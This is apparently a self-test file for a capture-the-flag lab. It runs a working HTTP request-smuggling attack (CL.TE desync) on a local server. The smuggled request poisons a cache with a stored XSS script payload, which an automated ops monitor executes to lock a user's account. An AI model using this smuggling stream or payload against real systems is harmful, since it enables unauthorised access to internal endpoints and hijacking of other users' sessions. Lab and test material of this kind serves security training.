// Self-check for cherry-popper-freight (M20) — request smuggling (CL.TE) -> cache
// poisoning -> stored XSS executed by an automated (non-human) ops monitor.
import assert from "node:assert/strict";
import { createFreightServer } from "../app/server.js";

const FLAG = "RP{cherry-popper-freight_k1_selftest}";
const events = [];
const srv = createFreightServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, o);

// Build a raw request stream whose embedded request declares BOTH Content-Length
// and Transfer-Encoding: chunked, with a smuggled internal request after the
// chunked terminator.
function smugglingStream(poisonPayload) {
  const inner = JSON.stringify({ path: "/track?id=CP-1986", content: poisonPayload });
  const smuggled =
    `POST /internal/cache/set HTTP/1.1\r\nHost: freight\r\nContent-Type: application/json\r\n` +
    `Content-Length: ${Buffer.byteLength(inner)}\r\n\r\n${inner}`;
  return `POST /track HTTP/1.1\r\nHost: freight\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n${smuggled}`;
}

try {
  assert.equal((await req("/health")).status, 200);

  // The internal control plane is NOT reachable directly from the public side.
  const direct = await req("/internal/cache/set", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ path: "/track?id=CP-1986", content: "x" }) });
  assert.equal(direct.status, 403, "direct /internal/* must be blocked by the front");

  // A /proxy request WITHOUT the desync (no Transfer-Encoding) does not smuggle.
  const benign = `POST /track HTTP/1.1\r\nHost: freight\r\nContent-Length: 0\r\n\r\n`;
  const b = await (await req("/proxy", { method: "POST", headers: { "content-type": "application/octet-stream" }, body: benign })).json();
  assert.equal(b.front, "ok", "no desync -> plain forward");
  assert.equal(events.length, 0);

  // --- k1: smuggle the internal cache-set past the front via CL.TE desync. ---
  const payload = "<script>lockAccount('whistler_')</script><p>shipment held — account review</p>";
  const stream = smugglingStream(payload);
  const sm = await (await req("/proxy", { method: "POST", headers: { "content-type": "application/octet-stream" }, body: stream })).json();
  assert.equal(sm.front, "desync");
  assert.equal(sm.smuggled_to, "/internal/cache/set");
  assert.equal(sm.backend.poisoned, true);
  assert.equal(sm.backend.via, "front", "backend trusted it as an internal (front) request");
  assert.equal(sm.backend.freight_ops_key, FLAG, "reaching the internal endpoint returns the flag");

  // --- cache poisoning: the public track page now serves the attacker content. ---
  const track = await req("/track?id=CP-1986");
  const tbody = await track.text();
  assert.equal(track.headers.get("x-cache"), "HIT", "poisoned entry served from cache");
  assert.ok(tbody.includes("lockAccount('whistler_')"), "cache poisoned with the script payload");

  // --- k2: the automated ops monitor renders the poisoned page and acts on it. ---
  const tick = await (await req("/ops/tick", { method: "POST" })).json();
  assert.equal(tick.acted, "whistler_", "the non-human monitor executed the injected lock");
  assert.equal(tick.accounts["whistler_"].status, "LOCKED");
  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "account_locked_by_automation");
  assert.equal(events[0].evidence.via, "cache_poisoning->stored_xss");

  // A second tick does not emit a duplicate impact.
  await req("/ops/tick", { method: "POST" });
  assert.equal(events.length, 1, "impact emitted only once");

  console.log("[cherry-popper-freight] self-test OK — CL.TE smuggling -> cache poisoning -> XSS locks Whistler's account via the automated monitor.");
} finally {
  srv.close();
}
